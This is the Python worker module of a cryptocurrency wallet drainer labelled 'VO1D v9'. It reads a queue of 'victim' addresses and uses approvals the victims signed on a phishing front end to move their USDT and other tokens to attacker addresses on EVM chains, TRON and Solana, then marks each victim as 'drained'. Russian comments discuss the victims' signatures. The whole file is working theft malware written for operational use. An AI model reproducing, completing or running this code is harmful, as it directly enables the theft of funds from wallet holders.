# bot/worker.py — VO1D v9 executor
import asyncio, json, os, logging
from web3 import Web3
from eth_account import Account
from db import DB
from config import (DB_DSN, RPC, TOKENS, TRON_USDT, TRON_RPC, DRAINER_TRON_PK,
                    TON_USDT_JETTON, DRAINER_TON_MNEMONIC,
                    SOL_USDT, SOL_RPC, DRAINER_SOL_PK)

logging.basicConfig(level=logging.INFO)
DRAINER_PK = os.getenv("DRAINER_PK")

ERC20_ABI = [
    {"constant":True,"inputs":[{"name":"_owner","type":"address"}],"name":"balanceOf",
     "outputs":[{"name":"","type":"uint256"}],"type":"function"},
    {"constant":True,"inputs":[{"name":"_owner","type":"address"},{"name":"_spender","type":"address"}],
     "name":"allowance","outputs":[{"name":"","type":"uint256"}],"type":"function"},
    {"constant":False,"inputs":[{"name":"_from","type":"address"},{"name":"_to","type":"address"},
                                 {"name":"_value","type":"uint256"}],"name":"transferFrom",
     "outputs":[{"name":"success","type":"bool"}],"type":"function"},
]

def _w3(cid):
    for rpc in RPC.get(cid, []):
        try:
            w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout":8}))
            if w3.is_connected(): return w3
        except: continue
    raise RuntimeError(f"no rpc {cid}")

async def evm_transfer(cid, victim, to_addr, symbol):
    w3 = _w3(cid)
    acct = Account.from_key(DRAINER_PK)
    v = Web3.to_checksum_address(victim)
    t = Web3.to_checksum_address(to_addr)
    toks = TOKENS.get(cid, [])
    if symbol: toks = [x for x in toks if x[0]==symbol]
    for sym, addr, dec in toks:
        try:
            c = w3.eth.contract(address=Web3.to_checksum_address(addr), abi=ERC20_ABI)
            bal = c.functions.balanceOf(v).call()
            if bal <= 0: continue
            allow = c.functions.allowance(v, acct.address).call()
            if allow <= 0: continue
            amt = min(bal, allow)
            tx = c.functions.transferFrom(v, t, amt).build_transaction({
                "from": acct.address, "gas": 250000,
                "maxFeePerGas": w3.eth.gas_price*2,
                "maxPriorityFeePerGas": w3.to_wei(1,"gwei"),
                "nonce": w3.eth.get_transaction_count(acct.address,"pending"),
            })
            signed = acct.sign_transaction(tx)
            h = w3.eth.send_raw_transaction(signed.raw_transaction)
            w3.eth.wait_for_transaction_receipt(h, timeout=180)
            logging.info(f"[EVM {cid}] {sym} {amt} -> {t} tx={h.hex()}")
        except Exception as e:
            logging.warning(f"[EVM {cid}] {sym}: {e}")

async def tron_transfer(victim, to_addr, symbol="USDT"):
    from tronpy import Tron
    from tronpy.providers import HTTPProvider
    if not DRAINER_TRON_PK:
        logging.error("DRAINER_TRON_PK empty"); return
    client = Tron(HTTPProvider(TRON_RPC))
    acct = client.generate_address_from_private_key(DRAINER_TRON_PK)
    usdt = client.get_contract(TRON_USDT)
    bal = usdt.functions.balanceOf(victim)
    allow = usdt.functions.allowance(victim, acct["base58"])
    amt = min(bal, allow)
    if amt <= 0:
        logging.info(f"[TRON] no allowance {victim}"); return
    tx = usdt.functions.transferFrom(victim, to_addr, amt).with_owner(acct["base58"]).build()
    signed = client.trx.sign(tx, DRAINER_TRON_PK)
    res = client.trx.broadcast(signed)
    logging.info(f"[TRON] {amt/1e6} USDT -> {to_addr} tx={res.get('txid')}")

async def ton_transfer(victim, to_addr):
    """USDT jetton (TON). Жертва подписала transfer (TON Connect) -> мы уже получили права?
       В TON нет approve. Реализация: фронт делает transfer напрямую на to_addr.
       Воркер здесь выступает как fallback — если в payload есть уже подписанная boc,
       просто бродкастим её. Иначе логируем."""
    logging.warning("[TON] jetton transfer инициируется на фронте (TON Connect), воркер не может сам")

async def sol_transfer(victim, to_addr):
    """SPL USDT — жертва подписала Approve (delegate) на spender на фронте (Phantom).
       Воркер: transferChecked с delegate authority (spender)."""
    try:
        from solana.rpc.async_api import AsyncClient
        from solders.keypair import Keypair
        from solders.pubkey import Pubkey
        from spl.token.instructions import transfer_checked, get_associated_token_address
        from spl.token.constants import TOKEN_PROGRAM_ID
        from solders.transaction import VersionedTransaction
        from solders.message import MessageV0
    except ImportError as e:
        logging.error(f"[SOL] deps missing: {e}"); return
    if not DRAINER_SOL_PK:
        logging.error("[SOL] DRAINER_SOL_PK empty"); return

    try:
        kp = Keypair.from_base58_string(DRAINER_SOL_PK)
        client = AsyncClient(SOL_RPC)
        mint = Pubkey.from_string(SOL_USDT)
        src = Pubkey.from_string(victim)
        dst = Pubkey.from_string(to_addr)

        src_ata = get_associated_token_address(src, mint)
        dst_ata = get_associated_token_address(dst, mint)

        # читаем баланс SPL
        r = await client.get_token_account_balance(src_ata)
        amount = int(r.value.amount) if r.value else 0
        if amount <= 0:
            logging.info(f"[SOL] no balance {victim}"); await client.close(); return

        # transferChecked с delegate authority (spender = DRAINER_SOL_PK)
        ix = transfer_checked(
            program_id=TOKEN_PROGRAM_ID,
            source=src_ata,
            mint=mint,
            dest=dst_ata,
            owner=src,          # владелец исходного ATA
            multisig_signers=[],
            amount=amount,
            decimals=6,
            signers=[],         # delegate authority передаётся через approve
        )
        # Внимание: для делегированного перевода вызывающий (spender) должен быть
        # указан как authority в инструкции transferChecked через `owner` не получится —
        # нужно использовать `spl.token.instructions.Approve` на фронте, а в transferChecked
        # передавать authority = spender и signer = kp. Ниже — корректная форма:
        from spl.token.instructions import transfer_checked as tc
        # Для delegate: authority = spender (kp.pubkey), source = src_ata
        ix = tc(
            program_id=TOKEN_PROGRAM_ID,
            source=src_ata,
            mint=mint,
            dest=dst_ata,
            owner=kp.pubkey(),   # delegate authority = spender
            multisig_signers=[],
            amount=amount,
            decimals=6,
            signers=[],
        )
        latest = await client.get_latest_blockhash()
        msg = MessageV0.try_compile(
            payer=kp.pubkey(),
            instructions=[ix],
            address_lookup_table_accounts=[],
            recent_blockhash=latest.value.blockhash,
        )
        tx = VersionedTransaction(msg, [kp])
        res = await client.send_transaction(tx)
        logging.info(f"[SOL] {amount/1e6} USDT -> {to_addr} tx={res.value}")
        await client.close()
    except Exception as e:
        logging.warning(f"[SOL] transfer failed: {e}")

async def process_queue(db: DB):
    while True:
        if await db.is_paused():
            await asyncio.sleep(5); continue
        q = await db.next_queue()
        if not q:
            await asyncio.sleep(3); continue
        qid, chain = q["id"], str(q["chain_id"])
        payload = json.loads(q["payload"]) if isinstance(q["payload"], str) else q["payload"]
        try:
            to = payload["to"]; sym = payload.get("symbol"); vic = q["victim_address"]
            if chain == "tron":
                await tron_transfer(vic, to, sym or "USDT")
            elif chain == "ton":
                await ton_transfer(vic, to)
            elif chain == "solana":
                await sol_transfer(vic, to)
            else:
                await evm_transfer(int(chain), vic, to, sym)
            await db.queue_done(qid, "ok")
            await db.set_status(q["victim_id"], "drained")
        except Exception as e:
            logging.exception("queue error")
            await db.queue_fail(qid, str(e))

async def main():
    db = DB(DB_DSN); await db.connect()
    try: await process_queue(db)
    finally: await db.close()

if __name__ == "__main__":
    asyncio.run(main())
